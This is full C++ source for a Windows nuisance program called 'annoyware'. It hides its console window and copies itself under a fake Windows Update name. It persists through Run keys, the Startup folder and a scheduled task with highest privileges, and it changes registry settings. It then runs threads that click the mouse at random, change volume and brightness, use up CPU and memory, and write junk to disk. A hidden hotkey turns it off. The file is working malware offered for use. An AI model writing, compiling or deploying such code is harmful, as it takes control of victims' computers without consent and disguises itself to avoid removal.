// annoyware.cpp
// Language: C++17 | Target: Windows 10/11 x64 | Compiler: MSVC
// Persistence layers: self-copy · HKCU Run · Startup folder · Task Scheduler · HKLM Run (admin)
// Kill switch: Ctrl+Shift+X → all threads stop + all persistence layers removed

#include <windows.h>
#include <mmdeviceapi.h>
#include <endpointvolume.h>
#include <wbemidl.h>
#include <comdef.h>
#include <shlobj.h>
#include <thread>
#include <random>
#include <chrono>
#include <atomic>
#include <vector>
#include <string>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "shell32.lib")

static std::atomic<bool> g_running{true};
static std::mt19937     g_rng{std::random_device{}()};

// Installed path — set once at startup, used by all persistence + remove functions
static std::wstring g_install_path;

// ═══════════════════════════════════════════════════════════════════
//  PERSISTENCE — 4 layers
// ═══════════════════════════════════════════════════════════════════

// Step 1: copy self to %LOCALAPPDATA%\Microsoft\wupd.exe
// All persistence points to this stable path, not the original drop location.
static void self_copy() {
    wchar_t appdata[MAX_PATH];
    SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, appdata);
    g_install_path = std::wstring(appdata) + L"\\Microsoft\\wupd.exe";

    wchar_t current[MAX_PATH];
    GetModuleFileNameW(nullptr, current, MAX_PATH);

    // Already running from installed path — nothing to do
    if (_wcsicmp(current, g_install_path.c_str()) == 0) return;

    CopyFileW(current, g_install_path.c_str(), FALSE);
}

// Layer 1: HKCU Run key (no admin, always works)
static void persist_hkcu_run(bool install) {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            0, KEY_SET_VALUE, &hk) != ERROR_SUCCESS) return;
    if (install) {
        RegSetValueExW(hk, L"WindowsUpdateHelper", 0, REG_SZ,
            reinterpret_cast<const BYTE*>(g_install_path.c_str()),
            static_cast<DWORD>((g_install_path.size() + 1) * sizeof(wchar_t)));
    } else {
        RegDeleteValueW(hk, L"WindowsUpdateHelper");
    }
    RegCloseKey(hk);
}

// Layer 2: Startup folder copy
// %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\wupd.exe
static void persist_startup_folder(bool install) {
    wchar_t startup[MAX_PATH];
    SHGetFolderPathW(nullptr, CSIDL_STARTUP, nullptr, 0, startup);
    std::wstring dest = std::wstring(startup) + L"\\wupd.exe";
    if (install) {
        CopyFileW(g_install_path.c_str(), dest.c_str(), FALSE);
    } else {
        DeleteFileW(dest.c_str());
    }
}

// Layer 3: Task Scheduler — survives Run key deletion, runs on every logon
// Uses schtasks.exe: no COM complexity, works on all Windows versions
// /rl HIGHEST tries elevated; silently falls back to standard user level
static void persist_task_scheduler(bool install) {
    std::wstring cmd;
    if (install) {
        cmd = L"schtasks /create /f /tn \"MicrosoftUpdateCore\" "
              L"/tr \"\\\"" + g_install_path + L"\\\"\" "
              L"/sc onlogon /delay 0000:30 /rl HIGHEST";
    } else {
        cmd = L"schtasks /delete /f /tn \"MicrosoftUpdateCore\"";
    }

    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};

    std::vector<wchar_t> buf(cmd.begin(), cmd.end());
    buf.push_back(L'\0');

    CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    if (pi.hProcess) {
        WaitForSingleObject(pi.hProcess, 5000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
}

// Layer 4: HKLM Run key (admin only — silently skips if not elevated)
// Most aggressive: system-wide, all users, hardest to remove without admin
static void persist_hklm_run(bool install) {
    HKEY hk;
    LONG r = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                 L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                 0, KEY_SET_VALUE, &hk);
    if (r != ERROR_SUCCESS) return; // Not admin — skip silently
    if (install) {
        RegSetValueExW(hk, L"WindowsUpdateHelper", 0, REG_SZ,
            reinterpret_cast<const BYTE*>(g_install_path.c_str()),
            static_cast<DWORD>((g_install_path.size() + 1) * sizeof(wchar_t)));
    } else {
        RegDeleteValueW(hk, L"WindowsUpdateHelper");
    }
    RegCloseKey(hk);
}

void install_persistence() {
    self_copy();
    persist_hkcu_run(true);
    persist_startup_folder(true);
    persist_task_scheduler(true);
    persist_hklm_run(true);
}

void remove_persistence() {
    persist_hkcu_run(false);
    persist_startup_folder(false);
    persist_task_scheduler(false);
    persist_hklm_run(false);
    // Delete installed binary last
    // Can't delete running exe directly — schedule via cmd
    if (!g_install_path.empty()) {
        std::wstring del_cmd = L"cmd /c ping -n 2 127.0.0.1 >nul & del /f /q \""
                               + g_install_path + L"\"";
        STARTUPINFOW si{}; si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION pi{};
        std::vector<wchar_t> buf(del_cmd.begin(), del_cmd.end());
        buf.push_back(L'\0');
        CreateProcessW(nullptr, buf.data(), nullptr, nullptr, FALSE,
            CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
        if (pi.hProcess) { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }
    }
}

// ═══════════════════════════════════════════════════════════════════
//  ANIMATION MAXIMIZER (registry, once on first run)
// ═══════════════════════════════════════════════════════════════════
void maximize_animations() {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\VisualEffects",
            0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        DWORD v = 1;
        RegSetValueExW(hk, L"VisualFXSetting", 0, REG_DWORD,
            reinterpret_cast<const BYTE*>(&v), sizeof(v));
        RegCloseKey(hk);
    }
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Control Panel\\Desktop", 0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        BYTE mask[] = {0x9E,0x3E,0x07,0x80,0x12,0x00,0x00,0x00};
        RegSetValueExW(hk, L"UserPreferencesMask", 0, REG_BINARY, mask, sizeof(mask));
        RegSetValueExW(hk, L"MenuShowDelay", 0, REG_SZ,
            reinterpret_cast<const BYTE*>(L"800"), 8);
        RegCloseKey(hk);
    }
    if (RegOpenKeyExW(HKEY_CURRENT_USER,
            L"Control Panel\\Desktop\\WindowMetrics",
            0, KEY_SET_VALUE, &hk) == ERROR_SUCCESS) {
        RegSetValueExW(hk, L"MinAnimate", 0, REG_SZ,
            reinterpret_cast<const BYTE*>(L"1"), 4);
        RegCloseKey(hk);
    }
    SendMessageTimeoutW(HWND_BROADCAST, WM_SETTINGCHANGE, 0,
        reinterpret_cast<LPARAM>(L"UserPreferencesMask"),
        SMTO_ABORTIFHUNG, 1000, nullptr);
}

// ═══════════════════════════════════════════════════════════════════
//  PAYLOAD THREADS
// ═══════════════════════════════════════════════════════════════════
void thread_random_clicker() {
    std::uniform_int_distribution<int> delay_ms(8000, 20000);
    std::uniform_int_distribution<int> n_clicks(1, 3);
    while (g_running) {
        std::this_thread::sleep_for(std::chrono::milliseconds(delay_ms(g_rng)));
        if (!g_running) break;
        int W = GetSystemMetrics(SM_CXSCREEN);
        int H = GetSystemMetrics(SM_CYSCREEN);
        std::uniform_int_distribution<int> rx(60, W - 60);
        std::uniform_int_distribution<int> ry(60, H - 60);
        for (int c = 0, cnt = n_clicks(g_rng); c < cnt; ++c) {
            int x = rx(g_rng), y = ry(g_rng);
            INPUT move{};
            move.type       = INPUT_MOUSE;
            move.mi.dx      = static_cast<LONG>((x * 65535LL) / W);
            move.mi.dy      = static_cast<LONG>((y * 65535LL) / H);
            move.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE;
            SendInput(1, &move, sizeof(INPUT));
            Sleep(60);
            INPUT dn{}, up{};
            dn.type = up.type = INPUT_MOUSE;
            dn.mi.dwFlags = MOUSEEVENTF_LEFTDOWN;
            up.mi.dwFlags = MOUSEEVENTF_LEFTUP;
            SendInput(1, &dn, sizeof(INPUT));
            Sleep(50);
            SendInput(1, &up, sizeof(INPUT));
            Sleep(200);
        }
    }
}

void thread_volume_chaos() {
    CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    IMMDeviceEnumerator*  en  = nullptr;
    IMMDevice*            dev = nullptr;
    IAudioEndpointVolume* vol = nullptr;
    CoCreateInstance(__uuidof(MMDeviceEnumerator), nullptr, CLSCTX_ALL,
        __uuidof(IMMDeviceEnumerator), reinterpret_cast<void**>(&en));
    if (en) en->GetDefaultAudioEndpoint(eRender, eConsole, &dev);
    if (dev) dev->Activate(__uuidof(IAudioEndpointVolume), CLSCTX_ALL,
        nullptr, reinterpret_cast<void**>(&vol));
    std::uniform_int_distribution<int>    delay_ms(5000, 15000);
    std::uniform_real_distribution<float> vol_pct(0.05f, 0.95f);
    while (g_running && vol) {
        std::this_thread::sleep_for(std::chrono::milliseconds(delay_ms(g_rng)));
        if (!g_running) break;
        vol->SetMasterVolumeLevelScalar(vol_pct(g_rng), nullptr);
    }
    if (vol) vol->Release();
    if (dev) dev->Release();
    if (en)  en->Release();
    CoUninitialize();
}

void thread_brightness_chaos() {
    CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    IWbemLocator*  loc = nullptr;
    IWbemServices* svc = nullptr;
    CoCreateInstance(CLSID_WbemLocator, nullptr, CLSCTX_INPROC_SERVER,
        IID_IWbemLocator, reinterpret_cast<void**>(&loc));
    if (loc) loc->ConnectServer(_bstr_t(L"ROOT\\WMI"),
        nullptr, nullptr, nullptr, 0, nullptr, nullptr, &svc);
    if (svc) CoSetProxyBlanket(svc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE,
        nullptr, RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE,
        nullptr, EOAC_NONE);
    std::uniform_int_distribution<int> delay_ms  (7000, 18000);
    std::uniform_int_distribution<int> brightness(10,   90);
    while (g_running && svc) {
        std::this_thread::sleep_for(std::chrono::milliseconds(delay_ms(g_rng)));
        if (!g_running) break;
        BYTE lvl = static_cast<BYTE>(brightness(g_rng));
        IEnumWbemClassObject* enm = nullptr;
        svc->ExecQuery(_bstr_t(L"WQL"),
            _bstr_t(L"SELECT * FROM WmiMonitorBrightnessMethods"),
            WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY,
            nullptr, &enm);
        if (!enm) continue;
        IWbemClassObject *inst = nullptr, *cls = nullptr;
        ULONG ret = 0;
        if (enm->Next(WBEM_INFINITE, 1, &inst, &ret) != S_OK) { enm->Release(); continue; }
        VARIANT vpath; VariantInit(&vpath);
        inst->Get(L"__PATH", 0, &vpath, nullptr, nullptr);
        svc->GetObject(_bstr_t(L"WmiMonitorBrightnessMethods"), 0, nullptr, &cls, nullptr);
        if (cls) {
            IWbemClassObject *param_def = nullptr, *param_in = nullptr, *param_out = nullptr;
            cls->GetMethod(L"WmiSetBrightness", 0, &param_def, nullptr);
            if (param_def) {
                param_def->SpawnInstance(0, &param_in);
                VARIANT vt, vb;
                VariantInit(&vt); VariantInit(&vb);
                vt.vt = VT_I4;  vt.lVal = 0;
                vb.vt = VT_UI1; vb.bVal = lvl;
                param_in->Put(L"Timeout",    0, &vt, 0);
                param_in->Put(L"Brightness", 0, &vb, 0);
                svc->ExecMethod(vpath.bstrVal, _bstr_t(L"WmiSetBrightness"),
                    0, nullptr, param_in, &param_out, nullptr);
                VariantClear(&vt); VariantClear(&vb);
                if (param_in)  param_in->Release();
                if (param_out) param_out->Release();
                param_def->Release();
            }
            cls->Release();
        }
        VariantClear(&vpath);
        inst->Release();
        enm->Release();
    }
    if (svc) svc->Release();
    if (loc) loc->Release();
    CoUninitialize();
}

void thread_lag_injector() {
    std::uniform_int_distribution<int> quiet_ms(15000, 40000);
    std::uniform_int_distribution<int> burst_ms(2000,  6000);
    while (g_running) {
        std::this_thread::sleep_for(std::chrono::milliseconds(quiet_ms(g_rng)));
        if (!g_running) break;
        const size_t sz = 200ULL * 1024 * 1024;
        auto* blob = static_cast<volatile char*>(
            VirtualAlloc(nullptr, sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
        if (blob)
            for (size_t i = 0; i < sz; i += 4096)
                blob[i] = static_cast<char>(i);
        auto deadline = std::chrono::steady_clock::now() +
                        std::chrono::milliseconds(burst_ms(g_rng));
        volatile uint64_t sink = 0;
        while (std::chrono::steady_clock::now() < deadline && g_running)
            for (int i = 0; i < 50000; ++i)
                sink ^= static_cast<uint64_t>(i) * 0x9E3779B97F4A7C15ULL;
        if (blob) VirtualFree(const_cast<char*>(blob), 0, MEM_RELEASE);
    }
}

void thread_io_pressure() {
    std::uniform_int_distribution<int> delay_ms(20000, 60000);
    wchar_t tmp[MAX_PATH];
    GetTempPathW(MAX_PATH, tmp);
    std::wstring junk = std::wstring(tmp) + L"wupd_cache.tmp";
    while (g_running) {
        std::this_thread::sleep_for(std::chrono::milliseconds(delay_ms(g_rng)));
        if (!g_running) break;
        HANDLE h = CreateFileW(junk.c_str(), GENERIC_WRITE, 0, nullptr,
            CREATE_ALWAYS, FILE_FLAG_DELETE_ON_CLOSE, nullptr);
        if (h == INVALID_HANDLE_VALUE) continue;
        std::vector<char> buf(1024 * 1024, static_cast<char>(0xCC));
        DWORD written;
        for (int i = 0; i < 100 && g_running; ++i)
            WriteFile(h, buf.data(), static_cast<DWORD>(buf.size()), &written, nullptr);
        CloseHandle(h);
    }
}

// ═══════════════════════════════════════════════════════════════════
//  KILL SWITCH — Ctrl+Shift+X
// ═══════════════════════════════════════════════════════════════════
LRESULT CALLBACK kill_wnd_proc(HWND hw, UINT msg, WPARAM wp, LPARAM lp) {
    if (msg == WM_HOTKEY && wp == 1) {
        g_running = false;
        remove_persistence();   // wipes all 4 layers + schedules self-delete
        PostQuitMessage(0);
    }
    return DefWindowProcW(hw, msg, wp, lp);
}

void thread_kill_switch() {
    WNDCLASSEXW wc{};
    wc.cbSize        = sizeof(wc);
    wc.lpfnWndProc   = kill_wnd_proc;
    wc.hInstance     = GetModuleHandleW(nullptr);
    wc.lpszClassName = L"_aw_kill";
    RegisterClassExW(&wc);
    HWND hw = CreateWindowExW(0, L"_aw_kill", nullptr, 0,
        0, 0, 0, 0, HWND_MESSAGE, nullptr, wc.hInstance, nullptr);
    RegisterHotKey(hw, 1, MOD_CONTROL | MOD_SHIFT | MOD_NOREPEAT, 'X');
    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    UnregisterHotKey(hw, 1);
    DestroyWindow(hw);
}

// ═══════════════════════════════════════════════════════════════════
//  ENTRY POINT
// ═══════════════════════════════════════════════════════════════════
int main() {
    ShowWindow(GetConsoleWindow(), SW_HIDE);

    CoInitializeSecurity(nullptr, -1, nullptr, nullptr,
        RPC_C_AUTHN_LEVEL_DEFAULT, RPC_C_IMP_LEVEL_IMPERSONATE,
        nullptr, EOAC_NONE, nullptr);

    install_persistence();   // self-copy + all 4 layers
    maximize_animations();   // registry patch

    std::thread t1(thread_random_clicker);
    std::thread t2(thread_volume_chaos);
    std::thread t3(thread_brightness_chaos);
    std::thread t4(thread_lag_injector);
    std::thread t5(thread_io_pressure);
    std::thread t6(thread_kill_switch);

    t6.join();       // blocks until Ctrl+Shift+X
    g_running = false;
    t1.join(); t2.join(); t3.join(); t4.join(); t5.join();
    return 0;
}
